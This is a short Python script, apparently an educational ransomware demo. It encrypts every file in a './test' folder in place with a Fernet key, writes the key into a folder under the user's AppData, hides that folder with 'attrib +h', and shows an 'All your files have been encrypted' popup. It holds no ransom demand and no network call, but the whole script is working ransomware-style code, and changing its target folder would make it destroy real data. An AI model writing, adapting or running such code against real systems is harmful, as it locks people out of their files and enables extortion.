import os                         # File and folder operations
from cryptography.fernet import Fernet   # Encryption library
import tkinter as tk             # GUI library
from tkinter import messagebox   # Popup message boxes

files = []   # List to store file paths

# Walk through all files inside the test folder
for foldername, subfolders, filenames in os.walk("./test"):

    # Loop through every file found
    for file in filenames:

        # Skip the encryption script itself and the key file
        if file == "unread.py" or file == "thekey.key" or file == "read.py":
            continue

        # Create the full file path
        filepath = os.path.join(foldername, file)

        # Store file path in list
        files.append(filepath)

# Generate a new encryption key
key = Fernet.generate_key()

# Create hidden folder path inside AppData
hidden_folder = os.path.join(
    os.environ['USERPROFILE'],
    "AppData",
    "Local",
    "MyHiddenKeys"
)

# Create the folder if it doesn't exist
os.makedirs(hidden_folder, exist_ok=True)

# Full path for the key file
key_path = os.path.join(hidden_folder, "thekey.key")

# Save the encryption key into the file
with open(key_path, "wb") as thekey:
    thekey.write(key)

# Hide the folder in Windows
os.system(f'attrib +h "{hidden_folder}"')

# Loop through all collected files
for file in files:

    # Open file in binary read mode
    with open(file, "rb") as thefile:
        contents = thefile.read()

    # Encrypt file contents using the generated key
    content_enc = Fernet(key).encrypt(contents)

    # Open file again in binary write mode
    with open(file, "wb") as thefile:

        # Write encrypted data back into the file
        thefile.write(content_enc)

# Print success message in terminal
print("All your files have been encrypted.")

# Create tkinter window
root = tk.Tk()

# Hide the main tkinter window
root.withdraw()

# Show popup message
messagebox.showinfo(
    "Encryption Complete",
    "All your files have been encrypted!"
)
